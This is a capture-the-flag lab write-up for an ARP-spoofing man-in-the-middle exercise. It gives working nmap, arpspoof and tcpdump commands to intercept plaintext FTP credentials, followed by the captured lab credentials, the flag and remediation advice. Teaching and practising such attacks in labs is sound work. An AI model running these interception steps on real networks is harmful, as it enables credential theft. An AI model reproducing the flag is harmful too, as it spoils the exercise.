# Writeup — Lab 06: ARP Spoofing / MITM

- **Category:** Network  ·  **Difficulty:** Hard  ·  **Points:** 450
- **Flag:** `NEXIS{arp_sp00f_mitm_capture}`

## Scenario
An automated host (`bot`) logs into an FTP service on `target` on a loop using an
unencrypted protocol. The student must position between the two with ARP spoofing,
capture the credentials, and use them to read the flag.

## 1. Map the network
```bash
nmap -sn <subnet>         # identify bot and target IPs
```

## 2. Become the man in the middle
Enable forwarding so traffic still flows, then poison both directions:
```bash
sysctl -w net.ipv4.ip_forward=1
arpspoof -t <bot-ip> <target-ip> &
arpspoof -t <target-ip> <bot-ip> &
```

## 3. Capture the credentials
```bash
tcpdump -i eth0 -A port 21 | grep -Ei 'USER|PASS'
# USER svc_backup
# PASS B@ckup-Srv!ce2026
```

## 4. Use the credentials
```bash
ftp target
# svc_backup / B@ckup-Srv!ce2026
ftp> get flag.txt
cat flag.txt
```

## 5. Flag
```
NEXIS{arp_sp00f_mitm_capture}
```

## 6. Why it worked
ARP has no authentication, so forged ARP replies let an attacker on the same L2
segment reroute traffic through their host and read unencrypted protocols.

## 7. Remediation
- Use encrypted protocols so captured traffic is useless.
- Enable Dynamic ARP Inspection (DAI) and port security on switches.
- Use static ARP entries for critical hosts.

## References
- HackTricks — ARP Spoofing: https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-network#arp-spoofing
- dsniff / arpspoof: https://www.monkey.org/~dugsong/dsniff/
